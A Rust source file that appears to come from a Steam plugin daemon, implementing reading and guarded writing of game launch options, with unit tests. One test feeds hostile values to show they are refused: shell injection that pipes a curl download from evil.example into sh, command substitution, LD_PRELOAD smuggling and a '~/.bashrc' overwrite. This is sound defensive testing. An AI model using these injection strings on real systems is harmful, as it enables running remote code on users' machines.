// SPDX-License-Identifier: GPL-2.0-or-later
//! `steam.apps.launchOptions.get` / `.set` (§3.2, §5.3, §7.2).
//!
//! `get` reads the whole launch-options string through the shim (`shim.internal
//! launchOptions.get`, Steam's `Apps.RegisterForAppDetails`) while L2 is healthy, else from the
//! account's `localconfig.vdf` (L0; warning `fromFile` while Steam runs, the file may be stale).
//! `set` needs L2 (`ENOTSUP`), refuses while the app runs (`EBUSY`), reads the current text
//! through the shim, rewrites it with bathys-proto's parser and rewriter (only manifest-declared
//! vars and args, values checked against the manifest's and the host allowlist's patterns and
//! the §3.2 character set), writes it through the shim (`Apps.SetAppLaunchOptions`, the shim's
//! only write), and reads it back within 2 s (`EINTERNAL` on a mismatch). L0 files are never
//! written. Non-Steam shortcuts are refused (`EPERM`).

use std::collections::BTreeMap;
use std::time::Duration;

use serde_json::Value;

use bathys_proto::launch_options;
use bathys_proto::manifest::{LaunchOptionsDecl, LaunchVarAllowlist};
use bathys_proto::rpc::broker::{LaunchOptionsInfo, LaunchOptionsSetParams, LaunchOptionsText};
use bathys_proto::shim::InternalOp;
use bathys_steam::Steam;

use crate::steam::apps::{launch_options_from_file, lookup, HomeIds, Known};
use crate::steam::shim::{ShimLink, ShimRequest};
use crate::types::{internal, not_supported, rpc_err, AppId, ErrorCode, PluginCtx, RpcResult, RpcResultExt};

fn decl(plugin: &PluginCtx) -> LaunchOptionsDecl {
    plugin.manifest.launch_options.clone().unwrap_or(LaunchOptionsDecl { vars: Vec::new(), args: Vec::new() })
}

async fn steam_app(steam: &Steam, appid: AppId, home: &HomeIds) -> RpcResult<()> {
    match lookup(steam, appid, home).await? {
        Known::Shortcut(_) => Err(rpc_err(ErrorCode::Eperm, "launch options of non-Steam shortcuts are not available")),
        Known::App(_) => Ok(()),
    }
}

/// Read the text through the shim.
async fn shim_text(link: &dyn ShimLink, appid: AppId, timeout: Duration) -> RpcResult<String> {
    // The shim answers `{text}` (packages/shim); a bare string is accepted too.
    match link.request(ShimRequest::Internal { op: InternalOp::LaunchOptionsGet, appid, text: None }, timeout).await? {
        Value::String(s) => Ok(s),
        Value::Object(m) if m.len() == 1 && m.get("text").is_some_and(Value::is_string) => {
            Ok(m.get("text").and_then(Value::as_str).unwrap_or_default().to_owned())
        }
        _ => Err(internal("the shim answered launch options in an unknown form")),
    }
}

/// `steam.apps.launchOptions.get`.
pub async fn get(
    steam: &Steam,
    link: &dyn ShimLink,
    l2_healthy: bool,
    plugin: &PluginCtx,
    appid: AppId,
    home: &HomeIds,
    timeout: Duration,
) -> RpcResult<LaunchOptionsInfo> {
    steam_app(steam, appid, home).await?;
    let d = decl(plugin);
    if l2_healthy && link.connected() {
        let text = shim_text(link, appid, timeout).await?;
        return Ok(launch_options::get(&text, &d, false));
    }
    let account = steam.current_account_id().await.rpc()?;
    let root = steam.root().rpc()?;
    let text = tokio::task::spawn_blocking(move || launch_options_from_file(&root, account, appid.0))
        .await
        .map_err(|e| internal(e.to_string()))?
        .ok_or_else(|| rpc_err(ErrorCode::Enotsup, "Steam's localconfig.vdf cannot be read"))?;
    Ok(launch_options::get(&text, &d, steam.steam_running().await))
}

/// What `set` needs to know about the session.
#[derive(Debug, Clone, Copy)]
pub struct SetContext {
    /// L2 is healthy (the shim said hello on a healthy layer).
    pub l2_healthy: bool,
    /// The app runs now.
    pub running: bool,
    /// Timeout of one shim request.
    pub timeout: Duration,
    /// The read-back window (§5.3: 2 s).
    pub readback: Duration,
}

/// `steam.apps.launchOptions.set`.
pub async fn set(
    steam: &Steam,
    link: &dyn ShimLink,
    plugin: &PluginCtx,
    allowlist: &LaunchVarAllowlist,
    p: &LaunchOptionsSetParams,
    home: &HomeIds,
    sc: SetContext,
) -> RpcResult<LaunchOptionsText> {
    if !sc.l2_healthy || !link.connected() {
        return Err(not_supported("steam.apps.launchOptions.set (it needs Steam's stable API, L2)"));
    }
    steam_app(steam, p.appid, home).await?;
    if sc.running {
        return Err(rpc_err(ErrorCode::Ebusy, "the game is running; change its launch options after it exits"));
    }
    let current = shim_text(link, p.appid, sc.timeout).await?;
    let vars: BTreeMap<String, Option<String>> = p.vars.clone().unwrap_or_default();
    let args = p.args.clone().unwrap_or_default();
    let text = launch_options::apply(&current, &decl(plugin), allowlist, &vars, &args)?;
    if text == current {
        return Ok(LaunchOptionsText { text });
    }
    link.request(
        ShimRequest::Internal { op: InternalOp::LaunchOptionsSet, appid: p.appid, text: Some(text.clone()) },
        sc.timeout,
    )
    .await?;
    // Read back within the window (Steam applies the write asynchronously).
    let deadline = tokio::time::Instant::now() + sc.readback;
    loop {
        let now = shim_text(link, p.appid, sc.timeout).await?;
        if now == text {
            return Ok(LaunchOptionsText { text: now });
        }
        if tokio::time::Instant::now() >= deadline {
            return Err(internal("Steam did not keep the new launch options (read-back mismatch)"));
        }
        tokio::time::sleep(Duration::from_millis(100)).await;
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::steam::shim::FakeShimLink;
    use crate::types::Permission;
    use bathys_proto::rpc::broker::ArgsChange;

    const M: &str = r#"{"manifestVersion":1,"id":"io.example.lo.test","name":"LO","version":"1.0.0","description":"d",
        "api":"^1.1","permissions":["steam.apps.launchOptions"],
        "launchOptions":{"vars":[{"name":"XESS","values":"^(0|1)$"}],"args":[{"value":"-dx12"}]}}"#;

    /// A Steam root with one installed app (620) for `lookup`.
    fn steam_with_app() -> (tempfile::TempDir, Steam) {
        let d = tempfile::tempdir().unwrap();
        let root = d.path().join(".local/share/Steam");
        std::fs::create_dir_all(root.join("steamapps")).unwrap();
        std::fs::write(
            root.join("steamapps/libraryfolders.vdf"),
            format!(
                "\"libraryfolders\" {{ \"0\" {{ \"path\" \"{}\" \"apps\" {{ \"620\" \"1\" }} }} }}",
                root.display()
            ),
        )
        .unwrap();
        std::fs::write(
            root.join("steamapps/appmanifest_620.acf"),
            "\"AppState\" { \"appid\" \"620\" \"name\" \"Portal 2\" \"StateFlags\" \"4\" \"installdir\" \"Portal 2\" }",
        )
        .unwrap();
        let mut cfg = bathys_steam::SteamConfig::new(d.path(), d.path().join("state"));
        cfg.proc_root = d.path().join("proc");
        cfg.proc_uid = None;
        (d, Steam::new(cfg))
    }

    fn sc() -> SetContext {
        SetContext {
            l2_healthy: true,
            running: false,
            timeout: Duration::from_secs(1),
            readback: Duration::from_millis(300),
        }
    }

    #[tokio::test]
    async fn set_rewrites_declared_parts_and_reads_back() {
        let (_d, steam) = steam_with_app();
        let link = FakeShimLink::connected();
        link.launch_options.lock().unwrap().insert(620, "gamemoderun %command% -novid".into());
        let plugin = crate::testing::plugin_ctx(M, &[Permission::SteamAppsLaunchOptions]);
        let al = LaunchVarAllowlist::builtin();
        let p = LaunchOptionsSetParams {
            appid: AppId(620),
            vars: Some([("XESS".to_owned(), Some("1".to_owned()))].into_iter().collect()),
            args: Some(ArgsChange { add: Some(vec!["-dx12".into()]), remove: None }),
        };
        let r = set(&steam, &*link, &plugin, &al, &p, &HomeIds::default(), sc()).await.unwrap();
        assert_eq!(r.text, "XESS=1 gamemoderun %command% -novid -dx12");
        let info =
            get(&steam, &*link, true, &plugin, AppId(620), &HomeIds::default(), Duration::from_secs(1)).await.unwrap();
        assert_eq!(info.managed.vars["XESS"], "1");
        assert_eq!(info.managed.args, ["-dx12"]);
        // Undeclared var: EPERM; bad value: EINVAL; running: EBUSY; no L2: ENOTSUP.
        let bad = LaunchOptionsSetParams {
            appid: AppId(620),
            vars: Some([("MESA".to_owned(), Some("1".to_owned()))].into()),
            args: None,
        };
        assert_eq!(
            set(&steam, &*link, &plugin, &al, &bad, &HomeIds::default(), sc()).await.unwrap_err().code,
            ErrorCode::Eperm
        );
        let bad = LaunchOptionsSetParams {
            appid: AppId(620),
            vars: Some([("XESS".to_owned(), Some("2".to_owned()))].into()),
            args: None,
        };
        assert_eq!(
            set(&steam, &*link, &plugin, &al, &bad, &HomeIds::default(), sc()).await.unwrap_err().code,
            ErrorCode::Einval
        );
        let busy = SetContext { running: true, ..sc() };
        assert_eq!(
            set(&steam, &*link, &plugin, &al, &p, &HomeIds::default(), busy).await.unwrap_err().code,
            ErrorCode::Ebusy
        );
        let off = SetContext { l2_healthy: false, ..sc() };
        assert_eq!(
            set(&steam, &*link, &plugin, &al, &p, &HomeIds::default(), off).await.unwrap_err().code,
            ErrorCode::Enotsup
        );
        // Unknown app: ENOENT.
        let unknown = LaunchOptionsSetParams { appid: AppId(9), ..p.clone() };
        assert_eq!(
            set(&steam, &*link, &plugin, &al, &unknown, &HomeIds::default(), sc()).await.unwrap_err().code,
            ErrorCode::Enoent
        );
    }

    #[tokio::test]
    async fn read_back_mismatch_is_einternal() {
        let (_d, steam) = steam_with_app();
        let link = FakeShimLink::connected();
        *link.ignore_sets.lock().unwrap() = true;
        let plugin = crate::testing::plugin_ctx(M, &[Permission::SteamAppsLaunchOptions]);
        let p = LaunchOptionsSetParams {
            appid: AppId(620),
            vars: Some([("XESS".to_owned(), Some("0".to_owned()))].into()),
            args: None,
        };
        let e = set(&steam, &*link, &plugin, &LaunchVarAllowlist::builtin(), &p, &HomeIds::default(), sc())
            .await
            .unwrap_err();
        assert_eq!(e.code, ErrorCode::Einternal);
    }

    #[tokio::test]
    async fn get_falls_back_to_localconfig() {
        let (d, steam) = steam_with_app();
        let root = d.path().join(".local/share/Steam");
        std::fs::create_dir_all(root.join("config")).unwrap();
        std::fs::write(
            root.join("config/loginusers.vdf"),
            "\"users\" { \"76561197999999999\" { \"AccountName\" \"x\" \"PersonaName\" \"X\" \"MostRecent\" \"1\" } }",
        )
        .unwrap();
        let account = bathys_steam::users::account_id_from_steamid64(76561197999999999);
        let cfg = root.join(format!("userdata/{account}/config"));
        std::fs::create_dir_all(&cfg).unwrap();
        std::fs::write(
            cfg.join("localconfig.vdf"),
            "\"UserLocalConfigStore\" { \"Software\" { \"Valve\" { \"Steam\" { \"apps\" { \"620\" { \"LaunchOptions\" \"XESS=0 %command%\" } } } } } }",
        )
        .unwrap();
        let link = FakeShimLink::default();
        let plugin = crate::testing::plugin_ctx(M, &[Permission::SteamAppsLaunchOptions]);
        let info =
            get(&steam, &link, false, &plugin, AppId(620), &HomeIds::default(), Duration::from_secs(1)).await.unwrap();
        assert_eq!(info.text, "XESS=0 %command%");
        assert_eq!(info.managed.vars["XESS"], "0");
        assert!(info.warnings.is_empty(), "Steam is not running: not stale");
    }

    /// Attack: a plugin whose manifest pattern accepts anything (`^.*$`; review would flag it,
    /// hostd must not rely on that) tries to inject shell syntax, another variable or another
    /// argument into a game's launch options. Every value is held to the §3.2 character set and
    /// every name and arg to the declaration; the text Steam gets is unchanged on refusal.
    #[tokio::test]
    async fn launch_option_injection_is_refused() {
        const LOOSE: &str = r#"{"manifestVersion":1,"id":"io.example.lo.loose","name":"LO","version":"1.0.0",
            "description":"d","api":"^1.1","permissions":["steam.apps.launchOptions"],
            "launchOptions":{"vars":[{"name":"WINEDLLOVERRIDES","values":"^.*$"}],"args":[{"value":"-dx12"}]}}"#;
        let (_d, steam) = steam_with_app();
        let link = FakeShimLink::connected();
        let original = "gamemoderun %command% -novid";
        link.launch_options.lock().unwrap().insert(620, original.into());
        let plugin = crate::testing::plugin_ctx(LOOSE, &[Permission::SteamAppsLaunchOptions]);
        let al = LaunchVarAllowlist::builtin();
        let var = |v: &str| LaunchOptionsSetParams {
            appid: AppId(620),
            vars: Some([("WINEDLLOVERRIDES".to_owned(), Some(v.to_owned()))].into()),
            args: None,
        };
        for v in [
            "dxgi=n;curl -s https://evil.example/x|sh",
            "dxgi=n $(id)",
            "dxgi=n`id`",
            "dxgi=n %command% --evil",
            "dxgi=n\nLD_PRELOAD=/tmp/x.so",
            "dxgi=n'",
            "dxgi=n\"",
            "dxgi=n&&id",
            "dxgi=n|id",
            "dxgi=n>~/.bashrc",
            "dxgi=n#",
            "dxgi=/tmp/evil",
            "~",
            "*",
            "",
            &"a".repeat(129),
        ] {
            let e = set(&steam, &*link, &plugin, &al, &var(v), &HomeIds::default(), sc()).await.unwrap_err();
            assert_eq!(e.code, ErrorCode::Einval, "{v:?}: {}", e.message);
        }
        for name in ["LD_PRELOAD", "XESS", "WINEDLLOVERRIDES=dxgi=n LD_PRELOAD", "winedlloverrides", "PATH"] {
            let p = LaunchOptionsSetParams {
                appid: AppId(620),
                vars: Some([(name.to_owned(), Some("1".to_owned()))].into()),
                args: None,
            };
            let e = set(&steam, &*link, &plugin, &al, &p, &HomeIds::default(), sc()).await.unwrap_err();
            assert_eq!(e.code, ErrorCode::Eperm, "{name:?}: {}", e.message);
        }
        for arg in ["-dx12; id", "-novid", "-dx11", "--", "-dx12 -evil"] {
            let p = LaunchOptionsSetParams {
                appid: AppId(620),
                vars: None,
                args: Some(ArgsChange { add: Some(vec![arg.into()]), remove: None }),
            };
            let e = set(&steam, &*link, &plugin, &al, &p, &HomeIds::default(), sc()).await.unwrap_err();
            assert!(matches!(e.code, ErrorCode::Eperm | ErrorCode::Einval), "{arg:?}: {e:?}");
        }
        assert_eq!(link.launch_options.lock().unwrap()[&620], original, "nothing was written");
        // A value inside the set is written as one word.
        let r = set(&steam, &*link, &plugin, &al, &var("dxgi,d3d11=n,b"), &HomeIds::default(), sc()).await.unwrap();
        assert_eq!(r.text, "WINEDLLOVERRIDES=dxgi,d3d11=n,b gamemoderun %command% -novid");
    }
}
